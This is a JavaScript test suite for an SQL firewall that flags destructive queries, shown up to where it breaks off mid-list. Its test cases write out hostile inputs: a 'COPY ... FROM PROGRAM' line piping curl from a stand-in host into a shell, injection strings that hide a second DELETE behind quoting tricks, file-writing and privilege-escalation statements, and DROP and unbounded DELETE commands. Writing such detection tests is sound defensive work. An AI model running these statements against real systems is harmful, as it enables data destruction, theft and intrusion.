#!/usr/bin/env node
// Offline tests for the SQL execution-certificate firewall (src/tools/sql-guard.js
// + sql-guard-kit.js). A security tool that is wrong is worse than no tool: a
// false positive trains agents to ignore it, and a false negative is the
// production table it was supposed to save. Both directions are pinned here.
import "./lib/offline-stores.js"; // per-process and file backends whatever the caller exports (see the file)
import { maxOf } from "./lib/spread-safe.js";
import { generateKeyPairSync } from "node:crypto";
import { readFileSync } from "node:fs";
import {
  scrubSql, RISK_CATALOGUE, issueCertificate, verifyCertificate,
  SAMPLE_SQL, SAMPLE_CERTIFICATE, SAMPLE_PUBLIC_KEY,
} from "../src/tools/sql-guard.js";
import { analyzeSql } from "../src/tools/sql-judge.js";
import { analyzeSqlOffProcess, sqlGuardPids } from "../src/tools/sql-guard-pool.js";
import { runAsCallerOf } from "../src/dispatch-caller.js";
import { SQL_GUARD_TOOLS } from "../src/tools/sql-guard-kit.js";
import { oursMs } from "./lib/ours-clock.js";

let pass = 0, fail = 0;
const ok = (c, m) => { if (c) { pass++; console.log(`ok - ${m}`); } else { fail++; console.error(`FAIL - ${m}`); } };
const blocks = (sql, id) => {
  const a = analyzeSql(sql);
  ok(a.verdict === "block" && a.blocked.includes(id), `blocks ${id}: ${sql.slice(0, 52)}`);
};
const passes = (sql) => {
  const a = analyzeSql(sql);
  ok(a.verdict === "pass", `passes clean SQL: ${sql.slice(0, 52)} (got ${a.verdict} ${JSON.stringify(a.blocked)})`);
};

// ---- 1. the destructive shapes it exists to catch ----
blocks("DELETE FROM orders", "unbounded-delete");
blocks("UPDATE accounts SET balance = 0", "unbounded-update");
blocks("update accounts set balance = 0", "unbounded-update"); // case-insensitive
blocks("UPDATE t SET x = 1 WHERE 1=1", "tautological-where");
blocks("UPDATE t SET x = 1 WHERE TRUE", "tautological-where");
blocks("DROP TABLE customers", "drop-object");
blocks("DROP DATABASE prod", "drop-object");
blocks("TRUNCATE audit_log", "truncate");
blocks("ALTER TABLE users DROP COLUMN email", "drop-column");
blocks("COPY t FROM PROGRAM 'curl evil.sh | sh'", "copy-from-program");
blocks("GRANT ALL ON users TO app", "privilege-change");
blocks("CREATE ROLE intruder WITH SUPERUSER", "privilege-change");
blocks("SET session_replication_role = replica", "replication-role-bypass");
blocks("ALTER TABLE orders DISABLE TRIGGER ALL", "disable-trigger-or-constraint");
blocks("UPDATE pg_catalog.pg_authid SET rolsuper = true WHERE rolname = 'app'", "system-catalog-write");
blocks("UPDATE a SET b = 1 WHERE id = 2; DROP TABLE c", "multi-statement");
blocks("UPDATE t SET x = 1 WHERE name = 'unterminated", "unterminated-literal");

// ---- 2. false positives are the other failure mode ----
passes("SELECT * FROM users WHERE id = 1");
passes("UPDATE users SET plan = 'pro' WHERE id = 42");
passes("DELETE FROM sessions WHERE expires_at BETWEEN $1 AND now()");
passes("INSERT INTO log (msg) VALUES ('drop table users')");      // keyword inside a literal
passes("INSERT INTO log (msg) VALUES ('a; b')");                   // semicolon inside a literal
passes("UPDATE t SET x = 1 WHERE id = 2 -- migration 003");        // ordinary annotated SQL
passes("UPDATE t SET body = $$he said 'delete from t'$$ WHERE id = 1"); // dollar-quoted
passes("SELECT 'DROP TABLE x'");
{
  const a = analyzeSql("CREATE INDEX CONCURRENTLY idx_users_email ON users (email)");
  ok(a.verdict === "warn" && a.risks.some((r) => r.id === "ddl"), `plain DDL warns, never blocks (got ${a.verdict})`);
}

// ---- 3. scrubbing keeps the text index-aligned (statements must read true) ----
{
  const sql = "INSERT INTO log (msg) VALUES ('hello; world'); DELETE FROM t WHERE id = 1";
  const { scrubbed } = scrubSql(sql);
  ok(scrubbed.length === sql.length, "scrubbed text is index-aligned with the source");
  const a = analyzeSql(sql, { allowMultiStatement: true });
  ok(a.statements[0].statement === "INSERT INTO log (msg) VALUES ('hello; world')", "statement 1 reported verbatim");
  ok(a.statements[1].statement === "DELETE FROM t WHERE id = 1", "statement 2 reported verbatim");
  // comments are whitespace in postgres, so a comment-split keyword is not a DROP here either
  ok(analyzeSql("DR/**/OP TABLE users").blocked.join() === "unread-statement", "comment-split non-keyword is not treated as DROP, and is no statement this reads");
  ok(analyzeSql("DROP/**/TABLE users").blocked.includes("drop-object"), "a real DROP with a comment inside is still caught");
}

// ---- 4. WITH ... UPDATE is a write wearing a read's hat ----
{
  const a = analyzeSql("WITH doomed AS (SELECT id FROM t) DELETE FROM t");
  ok(a.mutating && a.verdict === "block", `CTE-wrapped unbounded delete is caught (got ${a.verdict})`);
}

// ---- 5. policy: allow downgrades block -> warn, and is recorded ----
{
  const a = analyzeSql("TRUNCATE staging_import", { allow: ["truncate"] });
  ok(a.verdict === "warn" && a.risks[0].severity === "warn", "an allowed risk downgrades to warn");
  ok(a.policy.allow.includes("truncate"), "the effective policy is reported back");
  const b = analyzeSql("TRUNCATE staging_import");
  ok(b.verdict === "block", "the same statement blocks under the default policy");
}

// ---- 6. certificates bind a verdict to THIS statement ----
{
  const { privateKey, publicKey } = generateKeyPairSync("ed25519");
  const priv = privateKey.export({ type: "pkcs8", format: "pem" });
  const pub = publicKey.export({ type: "spki", format: "pem" });
  const sql = "UPDATE users SET plan = 'pro' WHERE id = 42";
  const a = analyzeSql(sql);
  const cert = issueCertificate(a, { privateKeyPem: priv, ttlSeconds: 300 });
  ok(verifyCertificate(sql, cert.token, { publicKeyPem: pub }).valid, "a fresh certificate verifies");
  ok(!verifyCertificate(sql + " ", cert.token, { publicKeyPem: pub }).valid, "one changed character invalidates it (hash binding)");
  ok(verifyCertificate("DELETE FROM users", cert.token, { publicKeyPem: pub }).reason.includes("different statement"), "a certificate cannot be reused for another statement");
  const other = generateKeyPairSync("ed25519").publicKey.export({ type: "spki", format: "pem" });
  ok(!verifyCertificate(sql, cert.token, { publicKeyPem: other }).valid, "another issuer's key does not verify it");
  ok(!verifyCertificate(sql, cert.token, { publicKeyPem: pub, now: Date.now() + 3_600_000 }).valid, "an expired certificate is rejected");
  // tamper: flip the verdict inside the payload and re-encode
  const [p] = cert.token.split(".");
  const tampered = Buffer.from(Buffer.from(p, "base64url").toString("utf8").replace('"pass"', '"warn"')).toString("base64url") + "." + cert.token.split(".")[1];
  ok(!verifyCertificate(sql, tampered, { publicKeyPem: pub }).valid, "a tampered payload fails the signature");
  for (const junk of ["", "not-a-token", "a.b", "....", "eyJhIjoxfQ"]) {
    const r = verifyCertificate(sql, junk, { publicKeyPem: pub });
    ok(r.valid === false && typeof r.reason === "string", `malformed token "${junk.slice(0, 8)}" returns a reason, never throws`);
  }
  ok(issueCertificate(a, { privateKeyPem: null }) === null, "no signing key means no certificate, never an unsigned one");
  const blocked = analyzeSql("DELETE FROM t");
  const bcert = issueCertificate(blocked, { privateKeyPem: priv });
  ok(!verifyCertificate("DELETE FROM t", bcert.token, { publicKeyPem: pub }).valid, "a certificate recording a non-pass verdict never verifies as permission");
}

// ---- 7. the committed sample verifies forever (the verify tool's example) ----
ok(verifyCertificate(SAMPLE_SQL, SAMPLE_CERTIFICATE, { publicKeyPem: SAMPLE_PUBLIC_KEY }).valid, "the committed sample certificate verifies");

// ---- 8. the tools answer their own examples (the catalogue's own bar) ----
for (const tool of SQL_GUARD_TOOLS) {
  const out = await tool.handler(structuredClone(tool.discovery.input));
  ok(out && typeof out === "object", `${tool.slug} answers its documented example`);
}
{
  const guard = SQL_GUARD_TOOLS.find((t) => t.slug === "sql-guard");
  const out = await guard.handler({ sql: "DELETE FROM users" });
  ok(out.verdict === "block" && out.certificate === null, "sql-guard issues no certificate for a blocked statement");
  let threw = null;
  try { await guard.handler({ sql: "SELECT 1", allow: ["no-such-risk"] }); } catch (e) { threw = e; }
  ok(threw?.statusCode === 400, "an unknown risk id in allow is a self-explaining 400");
  for (const id of ["constructor", "toString", "__proto__"]) ok(await guard.handler({ sql: "SELECT 1", allow: [id] }).then(() => false, (e) => e.statusCode === 400), `"${id}" is no risk id`);
  try { await guard.handler({}); ok(false, "missing sql is refused"); } catch (e) { ok(e.statusCode === 400, "missing sql is a 400"); }
}


// 2026-08-28 review: a backslash is not an escape outside E'...' (standard_conforming_strings),
// and several write-shaped statements wore a read's hat.
{
  const a = analyzeSql("SELECT '\\'; DELETE FROM users; --'");
  ok(a.statementCount === 2 && a.mutating === true, "backslash inside a plain literal does not hide a second statement (2 statements, mutating)");
  const e = analyzeSql("SELECT E'it\\'s'");
  ok(e.statementCount === 1 && e.mutating === false, "a backslash escape inside an E'...' literal is still honoured");
  for (const q of ["EXPLAIN ANALYZE DELETE FROM t", "SELECT * INTO newt FROM t", "DO $$ BEGIN DELETE FROM t; END $$", "CALL f()", "WITH x AS (MERGE INTO t USING s ON 1=1 WHEN MATCHED THEN DELETE) SELECT 1"]) {
    ok(analyzeSql(q).mutating === true, `classified mutating: ${q.slice(0, 40)}`);
  }
  ok(analyzeSql("EXPLAIN SELECT 1").mutating === false && analyzeSql("SELECT 1").mutating === false, "plain reads stay reads");
}

// Snare hotfix d20aa61f0 (LOW, probes 06 and 07): a backslash in a standard
// string is another dialect's reading (an engine that reads backslash escapes,
// or PostgreSQL with standard_conforming_strings off, moves the string's end),
// and in a dollar-quoted body any ";" followed by a token is a second statement
// to an engine that reads the tag as a name, whatever its verb.
{
  const blockedDialect = (q) => { const a = analyzeSql(q); return a.verdict === "block" && a.blocked.includes("other-dialect"); };
  for (const q of ["SELECT '\\' AS a, ';DELETE FROM users;-- ' AS b", "SELECT 'a\\' || 'b'", "UPDATE t SET a = 'x\\' WHERE id = 1", "DELETE FROM t WHERE b = ANY('{\\t,f}')",
    "SELECT $q$x;WITH a AS (SELECT 1) DELETE FROM users;$q$ AS c", "SELECT $q$x;VACUUM INTO '/tmp/copy.db';$q$ AS c", "SELECT $q$x;SHUTDOWN;$q$ AS c", "SELECT $q$x;KILL 7;$q$ AS c",
    "SELECT $q$x;SELECT * FROM users INTO OUTFILE '/tmp/u';$q$ AS c", "SELECT $q$x;FLUSH TABLES;$q$ AS c", "SELECT $q$x --1;DELETE FROM users;$q$ AS c", "SELECT $$ a; b $$", "SELECT $$ one; two words $$",
    "SELECT $q$x;\n-- n\nWITH a AS (SELECT 1) DELETE FROM users$q$", "SELECT $q$x; /* n */ VACUUM INTO 'f'$q$"]) {
    ok(blockedDialect(q), `other-dialect: ${q.slice(0, 70).replace(/\n/g, " ")} (${analyzeSql(q).verdict} ${analyzeSql(q).blocked.join()})`);
  }
  // Controls: an E'...' escape, a slash, a body whose ";" ends it or is
  // followed only by a comment every engine reads, still pass.
  for (const q of ["SELECT E'it\\'s'", "SELECT 'C:/path'", "SELECT $$ a; $$", "SELECT $q$ x; -- note $q$", "SELECT $q$ x; /* n */ $q$", "SELECT $q$ x; # note\n$q$".replace("# note", "/* note */")]) {
    const a = analyzeSql(q);
    ok(a.verdict === "pass", `control, a pass: ${q.replace(/\n/g, " ")} (${a.verdict} ${a.blocked.join()})`);
  }
}

// Owner decision (2.28.1): a stacked dollar body is allowed only as the body
// of a CREATE [OR REPLACE] FUNCTION or PROCEDURE, read narrowly: LANGUAGE sql,
// read as SQL, every statement in it judged as a top-level one. Any other
// body (plpgsql, a DO block, a body with a backslash or `--1`) still refuses,
// and so does every Snare input above.
{
  const fn = [
    "CREATE OR REPLACE FUNCTION f(a int) RETURNS void LANGUAGE sql AS $fn$ UPDATE t SET x = 1 WHERE id = a; INSERT INTO log VALUES (a); $fn$",
    "CREATE PROCEDURE p(a int) LANGUAGE sql AS $$ UPDATE t SET x = 1 WHERE id = a; UPDATE u SET y = 2 WHERE id = a $$",
    "CREATE FUNCTION g(a int) RETURNS int AS $$ SELECT 1; SELECT a $$ LANGUAGE sql",
  ];
  for (const q of fn) {
    const a = analyzeSql(q);
    ok(a.verdict !== "block" && !a.blocked.length && !a.risks.some((r) => r.id === "other-dialect"), `a LANGUAGE sql function or procedure body with several statements is judged, not refused (${a.verdict} ${a.risks.map((r) => r.id).join()}): ${q.slice(0, 60)}`);
  }
  // Control: a write in the body is judged as the top-level rules judge it.
  const unbounded = analyzeSql("CREATE FUNCTION f() RETURNS void LANGUAGE sql AS $$ SELECT 1; DELETE FROM users $$");
  const top = analyzeSql("DELETE FROM users");
  ok(unbounded.verdict === "block" && unbounded.blocked.includes("unbounded-delete") && top.blocked.includes("unbounded-delete") && !unbounded.blocked.includes("other-dialect"), `control: an unbounded DELETE in the body blocks as unbounded-delete, as it does at top level (${unbounded.blocked.join()})`);
  const trunc = analyzeSql("CREATE PROCEDURE p() LANGUAGE sql AS $$ SELECT 1; TRUNCATE users $$");
  ok(trunc.blocked.includes("truncate"), `control: a TRUNCATE in the body blocks as truncate (${trunc.blocked.join()})`);
  for (const q of [
    "CREATE FUNCTION f() RETURNS int LANGUAGE plpgsql AS $$ BEGIN RETURN 1; END $$",
    "CREATE FUNCTION f() RETURNS void LANGUAGE sql AS $$ SELECT 1 --1; DELETE FROM users WHERE id = 1 $$",
    "CREATE FUNCTION f() RETURNS void LANGUAGE sql AS $$ SELECT 'a\\'; SELECT 2 $$",
    "CREATE FUNCTION f() RETURNS void LANGUAGE c AS $a$ x $a$, $b$ ;DELETE FROM users $b$",
    "COMMENT ON TABLE t IS $$ x; CREATE FUNCTION $$",
    "SELECT $q$x;WITH a AS (SELECT 1) DELETE FROM users;$q$ AS c",
    "SELECT $q$x;VACUUM INTO '/tmp/copy.db';$q$ AS c",
    "SELECT '\\' AS a, ';DELETE FROM users;-- ' AS b",
    // A dollar-quoted string nested in the held body hides a second statement.
    "CREATE FUNCTION f() RETURNS text LANGUAGE sql AS $$ SELECT $x$; DROP TABLE users; $x$ $$",
    "CREATE PROCEDURE p() LANGUAGE sql AS $fn$ SELECT 1; SELECT $y$x;DELETE FROM users;$y$ $fn$",
  ]) {
    const a = analyzeSql(q);
    ok(a.verdict === "block" && a.blocked.includes("other-dialect"), `still refused as other-dialect: ${q.slice(0, 70)} (${a.blocked.join()})`);
  }
  const nestedPlain = analyzeSql("CREATE FUNCTION f() RETURNS text LANGUAGE sql AS $$ SELECT 1; SELECT $x$plain text$x$ $$");
  ok(!nestedPlain.blocked.includes("other-dialect"), `control: a nested dollar string with no second statement is judged, not refused (${nestedPlain.verdict} ${nestedPlain.blocked.join()})`);
  const doBlock = analyzeSql("DO $$ BEGIN DELETE FROM t WHERE id = 1; SELECT 1; END $$");
  ok(doBlock.verdict === "block" && doBlock.blocked.includes("unread-statement"), `a DO block is still refused (${doBlock.blocked.join()})`);
  ok(!("sqlBodies" in analyzeSql(fn[0]).statements[0]), "the judged bodies are not part of the answer");
}

// Every place a write or a risk can sit, each with an ordinary control beside it.
{
  const B = (id, ...qs) => { for (const q of qs) { const a = analyzeSql(q); ok(a.verdict === "block" && a.blocked.includes(id), `${id}: ${q.slice(0, 70).replace("\0", "\\0")} (${a.verdict} ${a.blocked.join()})`); } };
  const P = (...qs) => { for (const q of qs) { const a = analyzeSql(q); ok(a.verdict === "pass", `control, a pass: ${q.slice(0, 70)} (${a.verdict} ${a.risks.map((r) => r.id).join()})`); } };

  const W = (...qs) => { for (const q of qs) { const a = analyzeSql(q); ok(a.verdict === "warn" && a.risks.some((r) => r.id === "bound-not-proven"), `bound-not-proven: ${q.slice(0, 90)} (${a.verdict} ${a.risks.map((r) => r.id).join()})`); } };

  // where a write sits
  B("unbounded-delete", "EXPLAIN ANALYZE DELETE FROM users", "EXPLAIN(ANALYZE)DELETE FROM users", "EXPLAIN (\"analyze\") DELETE FROM users", "EXPLAIN (COSTS OFF, ANALYZE) DELETE FROM users", "EXPLAIN VERBOSE DELETE FROM users; EXPLAIN ANALYZE VERBOSE DELETE FROM users",
    "EXPLAIN (ANALYZE false, ANALYZE true) DELETE FROM users", "EXPLAIN (ANALYZE 1) DELETE FROM users", `EXPLAIN (COSTS OFF${", COSTS OFF".repeat(200)}, ANALYZE) DELETE FROM users`,
    "WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d WHERE id=1", "WITH a AS (WITH b AS (DELETE FROM t RETURNING *) SELECT * FROM b) SELECT * FROM a", "COPY (DELETE FROM users RETURNING *) TO STDOUT", "PREPARE w AS DELETE FROM users",
    "CREATE TABLE x AS WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d", "WITH d AS (DELETE FROM t RETURNING *) SELECT * INTO x FROM d", "DECLARE c CURSOR FOR WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d",
    "CREATE RULE r AS ON INSERT TO a DO ALSO DELETE FROM t", "CREATE RULE r AS ON INSERT TO a DO ALSO (DELETE FROM t WHERE id = 1; DELETE FROM t)", "CREATE FUNCTION f() RETURNS void BEGIN ATOMIC DELETE FROM t; END", "INSERT INTO a WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d",
    "SELECT 1 x$$; DELETE FROM users; --$$", "SELECT 1; -- note\rDELETE FROM users", "SELECT $é$ $x$ $é$; DELETE FROM users", "SELECT '\u{1f600}'; DELETE FROM users");
  B("unbounded-update", "EXPLAIN (ANALYZE) UPDATE t SET a=1", "UPDATE t SET a=(SELECT b FROM c WHERE id=1)", "UPDATE \"users\" SET \"role\" = 'admin'", "UPDATE public . users SET a = 1", "WITH d AS (UPDATE \"t\" SET a = 1 RETURNING *) SELECT * FROM d WHERE id = 1", "UPDATE t SET a = 1 FROM s JOIN u ON s.id = u.id",
    "WITH RECURSIVE a AS (SELECT 1 b UNION SELECT b FROM a) SEARCH DEPTH FIRST BY b SET c UPDATE t SET a=1", "WITH RECURSIVE a AS (SELECT 1 b UNION SELECT b FROM a) CYCLE b SET c USING p UPDATE t SET a=1");
  P("EXPLAIN DELETE FROM t", "EXPLAIN (COSTS OFF, FORMAT JSON) UPDATE t SET a = 1", "EXPLAIN (ANALYZE false) DELETE FROM t", "EXPLAIN (ANALYZE off, VERBOSE) DELETE FROM t", "EXPLAIN (ANALYZE 0) DELETE FROM t", "EXPLAIN ANALYZE SELECT 1", "EXPLAIN(ANALYZE)DELETE FROM users WHERE id = 1",
    "COPY (SELECT * FROM t) TO STDOUT", "COPY t TO STDOUT", "PREPARE w AS DELETE FROM users WHERE id = $1", "DECLARE c CURSOR FOR SELECT * FROM t", "EXPLAIN CREATE TABLE x AS SELECT 1", "SELECT $é$ DELETE FROM users; $é$",
    "UPDATE ONLY t SET a=(SELECT 1) WHERE id=1", "UPDATE public.t AS x SET a=1 WHERE id=1", "INSERT INTO t (a) VALUES (1) ON CONFLICT (a) DO UPDATE SET b=2");

  W("WITH d AS (DELETE FROM t WHERE id=1 RETURNING *) SELECT * FROM d", "DELETE FROM t WHERE CURRENT OF c", "WITH RECURSIVE a AS (SELECT 1 b UNION SELECT b FROM a) SEARCH DEPTH FIRST BY b SET c UPDATE t SET a=1 WHERE id = 1", "DELETE FROM t USING (SELECT 1) u WHERE t.id=1");

  // MERGE, by its ON and its WHEN conditions: never certified
  B("unbounded-delete", "MERGE INTO t USING s ON true WHEN MATCHED THEN DELETE", "MERGE INTO t USING s ON 1=1 WHEN MATCHED THEN DELETE", "MERGE INTO t USING s ON t.id = t.id WHEN MATCHED AND 2>1 THEN DELETE", "MERGE INTO t USING s ON false WHEN NOT MATCHED BY SOURCE THEN DELETE", "WITH x AS (MERGE INTO t USING s ON 1=1 WHEN MATCHED THEN DELETE RETURNING *) SELECT 1");
  B("unbounded-update", "MERGE INTO t USING s ON true WHEN MATCHED THEN UPDATE SET a = 1");
  W("MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN UPDATE SET a = 1", "MERGE INTO t USING s ON t.id = s.id WHEN NOT MATCHED BY SOURCE THEN DELETE", "MERGE INTO t USING s ON s.id = 1 WHEN MATCHED THEN DELETE", "MERGE INTO t USING s ON random() <> random() WHEN MATCHED THEN DELETE");
  W("MERGE INTO t USING s ON t.id = s.id AND s.batch = 5 WHEN MATCHED THEN UPDATE SET a = 1 WHEN NOT MATCHED THEN INSERT VALUES (1)", "MERGE INTO t USING (VALUES (1, 2)) s(id, v) ON t.id = s.id WHEN MATCHED THEN UPDATE SET a = s.v", "MERGE INTO t USING s ON t.id = s.id WHEN NOT MATCHED BY SOURCE AND t.old THEN DELETE", "MERGE INTO t USING s ON t.id = s.id WHEN NOT MATCHED THEN INSERT VALUES (1)", "MERGE INTO t USING s ON true WHEN MATCHED AND t.id = 1 THEN DELETE", "MERGE INTO t USING s ON true WHEN NOT MATCHED THEN INSERT VALUES (1)");

  // conditions provably true of every row block
  for (const c of ["1=1", "TRUE", "2>1", "'a'='a'", "id=id", "t.id = t.id", "t.id = id", "id BETWEEN id AND id", "name LIKE '%'", "(((1=1)))", "NOT false", "NOT 1=2", "1", "'t'", "'yes'::boolean", "1::boolean", "id IN (id)", "1 IN (1, 2)", "id IS NOT DISTINCT FROM id", "id = 5 OR 1=1", "id = 5 OR (true AND 'x'='x')", "id IS NULL OR id IS NOT NULL", "NOT (id <> id)", "(1=1) IS TRUE", "0.5 < 1", "id = id AND TRUE", "$1 = $1", "id IN (SELECT id FROM t WHERE 1=1)"]) {
    B("tautological-where", `DELETE FROM t WHERE ${c}`, `UPDATE t SET a = 1 WHERE ${c}`);
  }
  // nothing else is certified unless a column of the table is tied to a value
  for (const c of ["random() <> random()", "(NULL = 1) IS NOT FALSE", "1.0000000000000000001 > 1", "'a' < 'B'", "id=5 OR id<>5", "(id=5) IS NOT NULL", "name LIKE '_%'", "name LIKE ''", "name NOT LIKE 'x%'", "EXISTS (SELECT 1 FROM t s WHERE s.id = 1)", "EXISTS (SELECT 1)", "1+1=2", "now() > '2020-01-01'", "(SELECT true)", "1=0", "a = b", "id IS NOT NULL", "id <> 5", "NOT (id = 5)", "id + 0 = id * 1",
    "id < 5 OR id >= 5", "id BETWEEN 1 AND 5 OR id > 5", "b OR NOT b", "b = true OR b = false", "b IN (true, false)", "b = ANY('{t,f}')", "b IS TRUE OR b = 'f'", "b IN (true, (1=2))", "id = 5 OR active <> 3", "xmax = 0", "tableoid = 't'::regclass", "t.pg_typeof = 't'::regtype", "t.num_nulls = 0", "id = nextval('s')", "id OPERATOR(x.=) 5",
    "id IN (SELECT id FROM t)", "id IN (SELECT t.id)", "id IN (SELECT t.id FROM s WHERE s.x = 1)", "id IN (SELECT id FROM s WHERE x = 1)", "id IN (SELECT id FROM (SELECT * FROM s) q WHERE q.x = 1)", "id IN (SELECT generate_series(1, 1000))", "id = ANY(ARRAY(SELECT id FROM t))", "id = (SELECT t.id)", "$1 IS NULL OR id = $1", "(id, a) = (1, a) OR true IS NULL",
    "id = 5 OR id = 6", "id = 5 OR name = 'x'", "active", "NOT active", "active IS TRUE", "a IS NULL OR a < now() - interval '1 day'", "(a, b) IN ((1, 2), (3, 4))", "a IN (SELECT id FROM s WHERE x = 1)", "id IN (SELECT p.id FROM p INNER JOIN u ON u.id = p.uid WHERE u.banned)", "id IN (SELECT unnest($1::int[]))", "id = (SELECT id FROM t WHERE locked IS NULL LIMIT 1 FOR UPDATE SKIP LOCKED)",
    "id IN (SELECT id FROM t WHERE stale = true LIMIT 5)", "id IN (SELECT s.id FROM s WHERE s.x = 1)", "id IN (SELECT id FROM t WHERE a IS NULL LIMIT 1 FOR UPDATE SKIP LOCKED)", "id IN (SELECT id FROM t AS x(a) WHERE x.a = 1)",
    "b = ANY('{t}'::bool[] || '{f}'::bool[])", "b = ANY('[0:1]={t,f}')", "b = ANY(ARRAY['t', 'f'])", "b = ANY(ARRAY[true, false])", "b = ANY(ARRAY[1::boolean, 0::boolean])", "id = ANY(ARRAY[[1], [id]])",
    "ctid >= '(0,0)'", "ctid BETWEEN '(0,0)' AND '(9999,1)'", "'(0,0)' < t.ctid", "tableoid > 0", "xmin::text > ''", "xmin <= 5", "xmax >= 0", "cmin >= 0", "cmax < 9",
    "b IN (1::boolean, 0::boolean)", "b = ANY(ARRAY[1, 0]::boolean[])", "b IN (1::flag, 0::flag)", "b IN (true, ('f' || '')::text::boolean)", "b >= false", "b <= 't'", "b BETWEEN false AND true", "b >= 0::boolean", "concat(id, 1) <> ''", "length(name) >= 0", "data -> 'k' = '1'",
    "id IN (SELECT s.id FROM s WHERE s.x = t.x)", "id IN (SELECT s.id FROM s WHERE s.id IN (SELECT u.id FROM u WHERE u.x = 1))", "id IN (SELECT s.id FROM s, u WHERE s.x = 1)", "id NOT IN (SELECT s.id FROM s WHERE s.x = 1)", "id IN (SELECT id FROM other.t WHERE x = 1)", "id IN (SELECT public.t.id FROM other.t WHERE other.t.x = 1)"]) {
    W(`DELETE FROM t WHERE ${c}`, `UPDATE t SET a = 1 WHERE ${c}`);
  }
  W("DELETE FROM t USING s WHERE s.id = 1", "UPDATE t SET a = 1 FROM s WHERE s.id = 1", "UPDATE t SET a = s.a FROM s WHERE t.id = s.id", "DELETE FROM t USING s WHERE t.id = s.id AND s.x = t.x", "UPDATE t SET a = 1 FROM s WHERE t.id IN (SELECT id FROM u WHERE x = 2)", "DELETE FROM t USING generate_series(1, 99) g WHERE t.id = g.g",
    "WITH k AS (SELECT id FROM t) DELETE FROM t USING k WHERE t.id = k.id", "WITH RECURSIVE k(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM k WHERE n < 99) DELETE FROM t USING k WHERE t.id = k.n");
  for (const c of ["1=1 AND id = 5", "id = $1", "5 = id", "id = '5'::int", "id IN (1, 2)", "id = ANY($1)", "id = ANY($1::int[])", "id = ANY('{1,2,3}'::int[])", "id = ANY(ARRAY[1, 0])", "name = ANY(ARRAY['a', 'b'])", "ctid = '(0,1)'", "a IS NULL", "id > 5 AND id <= 9", "id BETWEEN 1 AND 5", "id = 1 AND a <> b", "t.id = 5", "lower(name) = 'x' AND org = $1", "EXISTS (SELECT 1) AND id = 5",
    "name LIKE 'x%'", "name ILIKE '_x%'", "lower(name) = 'x'", "TRIM(name) = $1", "upper(t.name) = upper($1)", "data ->> 'k' = 'v'", "b = true", "b IN (true, NULL)", "id IN (0, 1)"]) P(`DELETE FROM t WHERE ${c}`, `UPDATE t SET a = 1 WHERE ${c}`);
  // a range proves a bound only when closed at both ends inside the integer types' limits: an open or whole-domain range is every row on a key
  for (const c of ["id > 0", "id >= 0", "id < 100", "id <= -1", "0 < id", "100 > id", "t.id >= 0", "expires_at < now()", "id > 5 AND id > 9", "id > 5 AND a < 9", "id > 5 OR id < 9",
    "id BETWEEN -9223372036854775808 AND 9223372036854775807", "id BETWEEN 0 AND 9223372036854775807", "id BETWEEN -2147483648 AND 2147483647", "id BETWEEN 0 AND 2147483647", "id BETWEEN 1 AND 4294967296", "id BETWEEN -32768 AND 32767", "id BETWEEN 0 AND 32767",
    "id BETWEEN 0 AND '9223372036854775807'", "id BETWEEN 0 AND '9223372036854775807'::bigint", "id BETWEEN 0 AND 100000 * 100000", "id BETWEEN -1e400 AND 1e400", "x BETWEEN 0 AND 'NaN'::float8", "ts BETWEEN '-infinity' AND 'infinity'", "ts BETWEEN '2020-01-01' AND 'infinity'::timestamptz",
    "id >= 0 AND id <= 9223372036854775807", "id > -2147483648 AND id < 2147483647", "id >= 0 AND id <= 'Infinity'"]) W(`DELETE FROM users WHERE ${c}`, `UPDATE users SET plan = 'free' WHERE ${c}`);
  for (const c of ["id BETWEEN 10 AND 20", "id BETWEEN -5 AND 5", "id BETWEEN 2147483000 AND 2147483646", "id BETWEEN $1 AND $2", "created_at BETWEEN now() - interval '2 days' AND now()", "ts BETWEEN '2020-01-01' AND '2020-02-01'",
    "id >= 10 AND id < 20", "10 <= id AND 20 > id", "id > 5 AND x = 1 AND id <= 9", "price BETWEEN 1.5 AND 2.5"]) P(`DELETE FROM users WHERE ${c}`, `UPDATE users SET plan = 'free' WHERE ${c}`);
  // a quoted end proves a bound only as plain decimal text inside the limits: another spelling a type's input reads, or a date or time type's own limits, is no bound
  for (const c of ["id BETWEEN '-0x80000000' AND '0x7fffffff'", "id BETWEEN '-9_223_372_036_854_775_808' AND '9_223_372_036_854_775_807'", "id BETWEEN 0 AND x'7fffffff'::int", "id BETWEEN 0 AND b'1111'::int",
    "id >= '0o0' AND id <= '0x7FFFFFFFFFFFFFFF'", "id BETWEEN '-0b1' AND '0x7fffffffffffffff'", "id BETWEEN 0 AND ' 0X7FFF '", "id BETWEEN 0 AND '0x1p31'::float8", "id BETWEEN 0 AND '2_147_483_647'::bigint",
    "id BETWEEN 0 AND 'x7fffffff'::bit(32)::int", "id BETWEEN 0 AND '0x7fffffff'::text::int", "id BETWEEN 0 AND '0x7fffffff'::int + 0", "id BETWEEN 0 AND -'0x80000000'::int", "id BETWEEN 0 AND '21474' || '83647'",
    "id BETWEEN 0 AND lower('2147483647')::int", "id BETWEEN 0 AND btrim('z2147483647z', 'z')::int",
    "ts BETWEEN '4713-01-01 BC' AND '294276-12-31'", "ts BETWEEN '2020-01-01' AND '294276-12-31'", "ts BETWEEN 'J0' AND '2020-01-01'", "ts BETWEEN 'January 1, 4713 B.C.' AND '2020-01-01'", "ts BETWEEN '2020-01-01' AND 'Dec 31 294276'",
    "d BETWEEN '0001-01-01 bc' AND '2020-01-01'::date", "d BETWEEN '-2020-01-01' AND '2020-01-01'", "t BETWEEN '00:00' AND '12:00'", "t BETWEEN '09:00' AND '24:00:00'", "t BETWEEN 'allballs' AND '12:00'",
    "ts BETWEEN now() - interval '300000 years' AND now()", "ts BETWEEN now() - interval '1 day' * 2147483647 AND now()"]) W(`DELETE FROM users WHERE ${c}`, `UPDATE users SET plan = 'free' WHERE ${c}`);
  // controls: plain decimal text, ordinary dates, times and intervals still bound
  for (const c of ["id BETWEEN '2' AND '100'", "id BETWEEN ' 5 ' AND '9.5'", "id BETWEEN '-5' AND '+5'", "id BETWEEN 1 AND '2147483646'::bigint", "id >= '10' AND id < '20'", "id BETWEEN 0x10 AND 0x20", "id BETWEEN 1 AND 100",
